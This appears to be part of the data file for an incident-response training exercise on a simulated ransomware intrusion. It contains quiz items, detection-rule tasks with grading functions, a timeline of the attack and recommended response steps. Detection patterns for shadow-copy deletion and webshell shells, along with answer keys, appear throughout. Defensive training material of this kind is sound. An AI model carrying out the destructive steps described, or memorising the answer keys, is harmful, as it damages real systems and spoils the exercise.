        explain: 'Defender was switched off, shadow copies and the backup catalog were deleted, and boot recovery was disabled on each server, all with built-in Windows tools.',
      },
      {
        id: 'q9', title: 'Calling card', norm: 'ext', hash: 'bcb500b5',
        prompt: 'What file extension did the ransomware add to encrypted files?',
        hint: 'source=file action=rename | table time host prev_path path',
        mitre: 'T1486 · Data Encrypted for Impact',
        explain: 'Each folder also got a KILN_README.txt ransom note. The binary was named winupd.exe and dropped into C:\\PerfLogs through the RDP clipboard (rdpclip.exe).',
      },
      {
        id: 'q10', title: 'Patient zero of the encryption', norm: 'host', hash: '8f9e1b24',
        prompt: 'Which server was encrypted first? (hostname)',
        hint: 'Filter on the ransomware extension, not just renames (one earlier rename was something else): source=file path="*.<ext>" | stats min(time) max(time) count by host',
        mitre: 'T1486 · Data Encrypted for Impact',
        explain: 'They hit the MES database server first, stopping SQL Server so the database files could be encrypted. That is why every press went down at 3:26 AM, before the file shares.',
      },
    ],
    DETECTIONS: [
      {
        id: 'd1', title: 'Web server spawning a shell',
        prompt: 'Write a rule that catches a webshell being used, whatever the file is called.',
        hint: 'What process runs the web app, and what should it never start?',
        truth: (e) => e.source === 'process' && e.parent === 'w3wp.exe',
        iocs: ['w9_form', '203.0.113.77', 'python-requests'],
        example: 'source=process parent=w3wp.exe',
        explain: 'IIS (w3wp.exe), Apache or Tomcat starting cmd or powershell is the strongest webshell signal there is. It doesn\'t care how the shell was uploaded.',
      },
      {
        id: 'd2', title: 'Shadow copy deletion',
        prompt: 'Write a rule that catches shadow copies being deleted, without flagging an admin who only lists them.',
        hint: 'A plain *shadows* match also catches "vssadmin list shadows". Match the tool and the destructive verb.',
        truth: (e) => e.source === 'process' && /delete shadows/i.test(e.cmd || ''),
        iocs: ['svc_sql', 'srv-sql01', 'srv-file01', 'srv-web01'],
        example: 'source=process process=vssadmin.exe cmd="*delete shadows*"',
        explain: 'Almost every ransomware family does this right before encrypting. It is one of the last chances to stop the attack.',
      },
      {
        id: 'd3', title: 'Mass file renaming',
        prompt: 'Write a rule that catches ransomware encrypting files, without relying on its file extension.',
        hint: 'Encryption looks like one process renaming lots of files on one host. Count renames by host and process.',
        truth: (e) => e.source === 'file' && e.action === 'rename' && /\.kiln$/i.test(e.path || ''),
        iocs: ['kiln', 'winupd'],
        example: 'source=file action=rename | stats count by host, process | search count>=10',
        explain: 'Every ransomware family picks a new extension; the behaviour of one process rapidly renaming many files does not change.',
      },
    ],
    REPORT_FACTS: [
      { label: 'Explains the way in', any: ['webshell', 'w9_form', 'upload form', '203.0.113.77'] },
      { label: 'Names the stolen account', any: ['svc_sql'] },
      { label: 'Mentions the remote access tool', any: ['anydesk'] },
      { label: 'Covers the data theft', any: ['rclone', 'mega', 'exfil'] },
      { label: 'Covers the encryption', any: ['encrypt', 'ransom', 'kiln'] },
    ],
    CHAIN: [
      ['01:12', 'ffuf scans the supplier portal from 203.0.113.77 and finds the W-9 upload form', 'q1'],
      ['01:24', 'w9_form.aspx webshell uploaded; commands run as SYSTEM', 'q2'],
      ['01:28', 'web.config read: svc_sql credentials exposed', 'q5'],
      ['01:34', 'AnyDesk installed silently for a remote desktop', 'q4'],
      ['01:52', 'Interactive logon on SRV-WEB01 as svc_sql', null, 'T1078.002 · Valid Accounts: Domain Accounts'],
      ['02:04', 'RDP into SRV-FILE01, then SRV-SQL01 at 02:31', 'q6'],
      ['02:18', 'rclone (renamed veeamsync.exe) copies Engineering and Finance to MEGA', 'q7'],
      ['03:12', 'Defender disabled, shadow copies and backup catalog deleted, recovery disabled', 'q8'],
      ['03:26', 'Encryption starts on SRV-SQL01, then SRV-FILE01 (03:31) and SRV-WEB01 (03:40)', 'q10'],
    ],
    response: [
      'Disconnect affected servers from the network but leave them powered on (memory evidence); block 203.0.113.77, the AnyDesk relay, and MEGA.',
      'Disable svc_sql and reset it plus every privileged account; assume the domain is compromised and check the DC.',
      'Restore from offline or immutable backups. Verify SRV-BKP01 and its repositories were not touched before trusting them.',
      'Fix the portal: validate upload file types, store uploads outside the web root, and run the app pool as a low-privilege identity.',
      'Move the web server into an isolated DMZ with no RDP to internal servers; alert on AnyDesk, rclone and vssadmin delete.',
      'Engineering and Finance data was stolen. Involve legal and insurance about extortion and notification duties.',
    ],
  });
})(typeof window !== 'undefined' ? window : globalThis);
